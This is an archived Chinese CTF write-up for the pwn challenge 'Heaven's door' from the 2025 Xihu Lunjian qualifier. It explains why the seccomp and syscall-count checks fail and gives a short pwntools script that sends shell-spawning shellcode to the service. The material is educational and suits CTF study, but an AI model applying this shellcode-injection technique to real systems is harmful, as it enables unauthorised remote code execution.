---
title: 西湖论剑 2025 初赛 - Heaven's door
author: RocketDev
blog_name: RocketDevlog
blog_url: https://rocketma.dev/
source_url: https://rocketma.dev/2025/08/01/heaven
published_at: '2025-08-01'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- CTF
- pwn
- noob
summary: Explore pwn blogs from here
license: 版权归原作者所有
content_hash: sha256:6843f69f1279d30c0dc9145fd9aa05dc40b0ed534e6be2c3c251e5fa8a5abbdb
---

> **原文标题**：西湖论剑 2025 初赛 - Heaven's door
> **作者 / 博客**：RocketDev（[RocketDevlog](https://rocketma.dev/)）
> **原文链接**：<https://rocketma.dev/2025/08/01/heaven>
> **发布日期**：2025-08-01 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 文件属性

| 属性 | 值 |
| --- | --- |
| Arch | amd64 |
| RELRO | Partial |
| Canary | on |
| NX | on |
| PIE | off |
| strip | no |

## seccomp rules

见下方图例

## 解题思路

可以读取0xc3个字节，执行shellcode，但是扫描了shellcode，只允许2个`syscall`。
仔细观察seccomp，整个防护是无效的！直接打常规的shellcode拿shell都行...

![diagram](./images/01.webp)

[官方wp](https://mp.weixin.qq.com/s/gXYLwdup6HYd_rETUSb9aA)的解法是切换64位/32位系统调用，
*dbgbgtf* 则在考虑再拼一个`syscall`出来。然而，貌似远程执行syscall后，rcx并不是 syscall
之后的地址，他利用rcx做偏移写0x5失败了，最终没有打通。

## EXPLOIT

```iseeu
from pwn import *
context.terminal = ['tmux','splitw','-h']
context.arch = 'amd64'
GOLD_TEXT = lambda x: f'\x1b[33m{x}\x1b[0m'
EXE = './heaven'

def payload(lo: int):
    global sh
    if lo & 4:
        sh = process(EXE)
        if lo & 2:
            gdb.attach(sh, 'set follow-fork-mode parent\nb *0x401709\nc')
    elif lo:
        sh = remote('127.0.0.1', 1336)
        if lo & 2:
            gdb.attach(('127.0.0.1', 1337), 'set follow-fork-mode parent\nb *0x401709\nc', EXE)
    else:
        sh = remote('', 9999)

    sh.send(asm(shellcraft.sh()))

    sh.clean()
    sh.interactive()
    sh.close()
```

## 参考

1. [第八届西湖论剑·中国杭州网络安全技能大赛初赛官方Write Up（下）](https://mp.weixin.qq.com/s/gXYLwdup6HYd_rETUSb9aA)
